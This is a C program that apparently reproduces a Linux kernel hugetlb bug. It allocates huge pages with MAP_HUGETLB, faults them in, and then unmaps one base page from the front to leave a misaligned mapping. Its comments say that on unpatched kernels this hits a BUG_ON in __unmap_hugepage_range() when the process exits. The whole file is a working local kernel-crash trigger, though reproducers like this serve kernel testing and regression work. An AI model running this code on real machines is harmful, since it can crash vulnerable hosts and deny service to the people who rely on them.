#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/mman.h>
#include <signal.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>

#ifndef MAP_HUGETLB
#error "This program requires MAP_HUGETLB support"
#endif

#ifndef MAP_HUGE_SHIFT
#define MAP_HUGE_SHIFT 26
#endif

#ifndef MAP_HUGE_MASK
#define MAP_HUGE_MASK 0x3f
#endif

static size_t read_hugepage_size(void)
{
    FILE *fp = fopen("/proc/meminfo", "re");
    char *line = NULL;
    size_t line_len = 0;
    size_t kb = 0;

    if (!fp)
        return 0;

    while (getline(&line, &line_len, fp) != -1) {
        if (sscanf(line, "Hugepagesize: %zu kB", &kb) == 1) {
            free(line);
            fclose(fp);
            return kb * 1024UL;
        }
    }

    free(line);
    fclose(fp);
    return 0;
}

static unsigned long hugepage_map_flag(size_t huge_size)
{
    unsigned long shift = 0;
    size_t tmp = huge_size;

    if (huge_size == 0 || (huge_size & (huge_size - 1)))
        return 0;

    while (tmp > 1) {
        tmp >>= 1;
        shift++;
    }

    return shift << MAP_HUGE_SHIFT;
}

static void fault_mapping(char *addr, size_t len, size_t stride)
{
    for (size_t off = 0; off < len; off += stride)
        addr[off] = 0xaa;
}

int main(int argc, char **argv)
{
    size_t huge_size = 0;
    char *endptr = NULL;
    long page_size = sysconf(_SC_PAGESIZE);
    size_t map_len;
    unsigned long huge_flag;
    int map_flags;
    char *mapping;

    if (argc > 1) {
        errno = 0;
        huge_size = strtoull(argv[1], &endptr, 0);
        if (errno || !endptr || *endptr != '\0') {
            fprintf(stderr, "Invalid huge page size '%s'\n", argv[1]);
            return EXIT_FAILURE;
        }
    }

    if (!huge_size)
        huge_size = read_hugepage_size();

    if (!huge_size) {
        fprintf(stderr,
                "Unable to determine HugeTLB size. "
                "Pass size in bytes as argv[1] or ensure /proc/meminfo is readable.\n");
        return EXIT_FAILURE;
    }

    if (page_size <= 0) {
        perror("sysconf(_SC_PAGESIZE)");
        return EXIT_FAILURE;
    }

    map_len = huge_size * 2;
    huge_flag = hugepage_map_flag(huge_size);
    map_flags = MAP_PRIVATE | MAP_ANONYMOUS | MAP_HUGETLB;
    if (huge_flag)
        map_flags |= huge_flag;

    printf("Requesting %zu bytes (%zu huge pages) using MAP_HUGETLB...\n",
           map_len, map_len / huge_size);

    mapping = mmap(NULL, map_len, PROT_READ | PROT_WRITE, map_flags, -1, 0);
    if (mapping == MAP_FAILED) {
        perror("mmap(MAP_HUGETLB)");
        fprintf(stderr,
                "Hint: ensure vm.nr_hugepages is large enough and you have CAP_IPC_LOCK.\n");
        return EXIT_FAILURE;
    }

    printf("Mapping established at %p (huge page size %zu bytes, base page %ld bytes)\n",
           mapping, huge_size, page_size);

    /* Populate the mapping so the kernel installs the PTEs we later tear down. */
    fault_mapping(mapping, map_len, page_size);

    /*
     * Deliberately unmap a PAGE_SIZE chunk from the front so the surviving
     * hugetlb VMA no longer starts at a huge-page-aligned address. When the
     * process later exits, exit_mmap() will hit the BUG() in
     * __unmap_hugepage_range() on kernels lacking the alignment fix.
     */
    printf("Calling munmap(%p, %ld) to carve out a misaligned chunk...\n",
           mapping, page_size);
    if (munmap(mapping, (size_t)page_size) != 0) {
        perror("munmap");
        return EXIT_FAILURE;
    }

    printf("Misaligned tail now begins at %p — exiting should trigger the BUG_ON.\n",
           mapping + page_size);
    printf("Sleeping for 2 seconds so you can watch dmesg before exit...\n");
    sleep(2);

    printf("Exiting now. On a vulnerable kernel you should see the hugetlb BUG splat.\n");
    return EXIT_SUCCESS;
}
